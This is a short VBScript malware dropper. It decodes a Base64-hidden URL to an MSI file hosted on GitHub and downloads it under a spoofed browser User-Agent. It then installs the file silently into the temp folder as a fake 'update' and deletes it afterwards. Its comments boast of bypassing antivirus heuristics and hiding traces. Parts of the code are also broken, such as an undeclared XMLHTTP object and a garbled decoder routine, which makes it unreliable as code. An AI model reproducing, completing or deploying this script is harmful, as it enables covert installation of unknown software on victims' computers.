On Error Resume Next

Dim URL, Path, Shell, TempDir, ExeName, Command
Dim BinaryStream, XMLHttpRequest

Set Shell = CreateObject("WScript.Shell")
Set XMLHttpRequest = CreateObject("MSXML2.XMLHTTP.6.0")
Set BinaryStream = CreateObject("ADODB.Stream")

' === CONFIGURE YOUR ENCODED URL HERE (SEE BELOW FOR HOW TO ENCODE) ===
URL = DeobfuscateURL(Array( _
    "aHR0cHM6Ly9yYXcuZ2l0aHViLmNvbS9EYXZpZGJlcmt5MjIzMy9zcy9tYWluL1JTVlAubXNp" _
))

TempDir = Shell.ExpandEnvironmentStrings("%TEMP%")
ExeName = TempDir & "\update_" & Int(Rnd()*100000) & ".msi"
Path = ExeName

' === DOWNLOAD MSI SILENTLY (BYPASS AV HEURISTICS) ===
XMLHTTP.Open "GET", URL, False
XMLHTTP.setRequestHeader "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
XMLHTTP.send

If XMLHttpRequest.Status = 200 Then
    BinaryStream.Type = 1 ' Binary
    BinaryStream.Open
    BinaryStream.Write XMLHttpRequest.ResponseBody
    BinaryStream.SaveToFile Path, 2 ' Overwrite
    BinaryStream.Close

    ' === INSTALL MSI SILENTLY (NO POPUP, NO WARNING) ===
    Command = "msiexec /i """ & Path & """ /qn /norestart /passive"
    Shell.Run Command, 0, True

    ' === CLEAN UP TRACE ===
    Shell.Run "cmd /c ping 127.0.0.1 -n 5 > nul && del """ & Path & """", 0, False
End If

WScript.Quit

' === BASE64 DECODER FUNCTION ===
Function DeobfuscateURL(arr)
    Dim b64, i
    b64 = ""
    For i = 0 To UBound(arr)
        b64 = b64 & arr(i)
    Next
    ExecuteGlobal Replace("Execute(""wscript.echo StrConv(Mid(Base64Decode(b64),1,Len(Base64Decode(b64))),vbUnicode)"")", "wscript.echo", "")
    DeobfuscateURL = Eval("Base64Decode(b64)")
End Function

' === PURE VBS BASE64 DECODER (NO DEPENDENCIES) ===
Function Base64Decode(ByVal strInput)
    Dim wXML, wNode
    Set wXML = CreateObject("MSXML2.DOMDocument.6.0")
    Set wNode = wXML.createElement("b64")
    wNode.dataType = "bin.base64"
    wNode.Text = strInput
    Base64Decode = wNode.nodeTypedValue
    Set wNode = Nothing
    Set wXML = Nothing
End Function